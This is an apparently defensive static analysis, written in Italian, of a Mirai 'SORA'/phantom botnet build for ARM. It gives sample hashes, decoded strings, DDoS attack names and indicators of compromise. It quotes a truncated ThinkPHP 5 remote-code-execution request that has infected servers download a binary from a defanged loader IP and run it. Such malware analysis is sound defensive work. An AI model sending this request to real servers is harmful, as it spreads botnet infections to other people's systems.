# 45 — Mirai "SORA" (phantom) con scanner ThinkPHP

Analisi solo statica (2026-12-19): nessun campione eseguito, nessun server contattato.

## Campioni

| File | Dimensione | SHA-256 |
|---|---:|---|
| `855ff47e9c1256e2_telnet_phantom.arm` | 106360 B | `855ff47e9c1256e252d2d6a313cd4d4ee2a6ce3339309f8e14986c92ae169cd3` |
| `4c84dc529d9462ae_telnet_phantom.arm7` | 106272 B | `4c84dc529d9462ae25be0140346a777725aa0b1d0f29c4cb4903878048ac8ef5` |

## Funzionamento

Due build (ARM e ARMv7) dello stesso codice, non strippate, con simboli Mirai (`table_*`, `killer_*`, `scanner_init`, `resolve_cnc_addr`, `watchdog_maintain`). La tabella si decodifica con XOR `0x54`: contiene `/bin/busybox SORA`, `SORA: applet not found`, `TSource Engine Query`, `/dev/watchdog`, `Connected To CNC`.

- Attacchi: `tcpsyn`, `tcpack`, `tcpstomp`, `tcpxmas`, `udpplain`, `udpgeneric`, `udpdns`, `udpvse`, `udphz`, `std`, `greip`, `greeth`.
- Scanner `thinkphp_scanner`: richiesta `/index.php?s=/index/\think\app/invokefunction&function=call_user_func_array&vars[0]=shell_exec…` che scarica `wget` da `64[.]118[.]145[.]54` in `/tmp/.p` e lo esegue (esecuzione di codice remoto in ThinkPHP 5).
- Blocco di istanza `/tmp/.phantom.lock` e `/data/local/tmp/.phantom.lock` (anche Android).

## IOC

- Loader `64[.]118[.]145[.]54` (percorso `/wget`); file `/tmp/.phantom.lock`, `/tmp/.p`.

## Limiti

Il dominio/indirizzo del C2 è letto dalla tabella (`resolv_lookup` con ripiego `inet_addr`) e **non è stato recuperato**.
